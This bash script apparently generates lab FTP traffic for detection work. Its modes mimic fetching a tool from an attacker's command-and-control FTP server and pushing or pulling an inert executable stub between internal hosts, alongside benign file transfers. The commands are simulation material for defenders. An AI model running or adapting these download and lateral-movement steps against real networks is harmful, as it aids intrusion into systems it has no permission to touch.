#!/bin/bash
# tnftp client: gen.sh <server> <mode>. An unknown mode exits 2 before sending anything.
# Throwaway lab account ftpuser:ftppass, valid only inside the lab's victim container.
set -euo pipefail
V="$1"; MODE="$2"
case "$MODE" in
  ftp-c2-download|ftp-lateral-upload|ftp-lateral-download|ftp-benign) ;;
  *) echo "unknown mode $MODE (ftp-c2-download, ftp-lateral-upload, ftp-lateral-download, ftp-benign)" >&2; exit 2 ;;
esac
cd /tmp
sleep 2   # port given as a number: the base image has no /etc/services
case "$MODE" in
  ftp-c2-download)     # T1105: fetch a tool from the attacker's Metasploit FTP server (any login works)
    tnftp -n -v "$V" 21 <<'EOF'
user operator x
binary
ls
get tool.exe
quit
EOF
    test -s /tmp/tool.exe ;;
  ftp-lateral-upload)  # T1570: push an inert MZ stub to another internal host's FTP server
    { printf 'MZ'; head -c 62 /dev/zero; printf 'LAB-INERT-STUB: not an executable, cyberlab ftp lab\n'; } > /tmp/lateral_tool.exe
    tnftp -n -v "$V" 21 <<'EOF'
user ftpuser ftppass
binary
cd files
put lateral_tool.exe
ls
quit
EOF
    ;;
  ftp-lateral-download) # T1570: pull the inert MZ stub from another internal host's FTP server
    tnftp -n -v "$V" 21 <<'EOF'
user ftpuser ftppass
binary
cd files
get tool.exe
quit
EOF
    test -s /tmp/tool.exe ;;
  ftp-benign)          # normal file use: list, fetch a report, upload notes
    printf 'meeting notes (lab text, benign)\n' > /tmp/notes-upload.txt
    tnftp -n -v "$V" 21 <<'EOF'
user ftpuser ftppass
cd files
ls
get report-2025-q1.txt
put notes-upload.txt
quit
EOF
    ;;
esac
echo "mode $MODE done"
